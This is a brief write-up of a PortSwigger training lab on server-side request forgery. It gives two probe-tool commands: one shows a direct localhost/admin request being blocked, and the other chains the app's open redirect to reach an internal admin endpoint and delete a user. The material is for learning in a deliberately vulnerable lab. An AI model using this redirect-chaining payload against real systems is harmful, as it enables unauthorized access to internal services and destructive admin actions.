# SSRF with filter bypass via open redirection vulnerability

https://portswigger.net/web-security/ssrf/lab-ssrf-filter-bypass-via-open-redirection

## Exploit

1. Confirm the direct request is blocked (non-blind, no-defence fails):
   `python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target http://localhost/admin`
2. Point the fetch at the app's open redirect (/product/nextProduct?path=) so it forwards to the internal host:
   `python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target '/product/nextProduct?currentProductId=1&path=http://192.168.0.12:8080/admin/delete?username=carlos'`
